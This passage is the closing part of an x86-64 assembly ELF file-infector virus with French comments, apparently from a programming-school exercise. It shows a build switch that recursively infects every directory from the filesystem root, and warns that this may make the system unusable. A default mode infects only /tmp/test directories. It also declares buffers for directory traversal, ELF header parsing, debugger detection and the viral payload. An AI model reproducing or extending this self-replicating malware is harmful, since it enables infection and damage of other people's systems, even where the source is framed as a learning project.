		; Peut rendre le système instable ou inutilisable.
		mov rdi, root_path      ; rdi = "/"
		call ft_process_dir     ; Infecter récursivement tout le système
	%else
		; MODE NORMAL: Infecter seulement les répertoires de test
		; Plus sûr pour les tests et démonstrations
		mov rdi, path1          ; rdi = "/tmp/test"
		call ft_process_dir     ; Infecter /tmp/test

		mov rdi, path2          ; rdi = "/tmp/test2"
		call ft_process_dir     ; Infecter /tmp/test2
	%endif

	; ÉTAPE 4: Quitter proprement
	mov rdi, 0              ; Code de retour = 0 (succès)
	EXIT 0                  ; Terminer le programme
	EXIT 0                  ; Double EXIT pour assurer la terminaison

; ========================================
; SECTION .bss - Variables non initialisées
; ========================================
; Buffers globaux alloués au lancement du programme.
; Ces buffers ne sont PAS dans le payload viral (trop gros).
; Le payload viral utilise la pile pour ses buffers.
; ----------------------------------------
section .bss

; Buffers pour le traitement des répertoires et fichiers
dirbuf:         resb 4096       ; Buffer pour getdents64 (lire les entrées de répertoire)
                                ; Taille: 4096 bytes = taille de page standard

pathbuf:        resb 512        ; Buffer pour construire les chemins complets
                                ; Ex: "/tmp/test/fichier.txt" ou "/proc/1234/comm"

elf_hdr:        resb 64         ; Buffer pour lire les en-têtes ELF (64 bytes)
                                ; Réutilisé aussi pour d'autres lectures temporaires

procname_buf:   resb 32         ; Buffer pour stocker le nom d'un processus
                                ; Utilisé par ft_check_debuggers

compressed_buf: resb 8192       ; Buffer pour stocker les données compressées (RLE)
                                ; 8192 bytes = 8KB (non utilisé actuellement)

phdr_buf:       resb 2048       ; Buffer pour lire les program headers
                                ; 2048 bytes = ~36 program headers (56 bytes chacun)

saved_r10:      resq 1          ; Sauvegarde temporaire du registre r10
                                ; Utilisé dans ft_process_dir pour préserver r10
                                ; 8 bytes (1 qword)
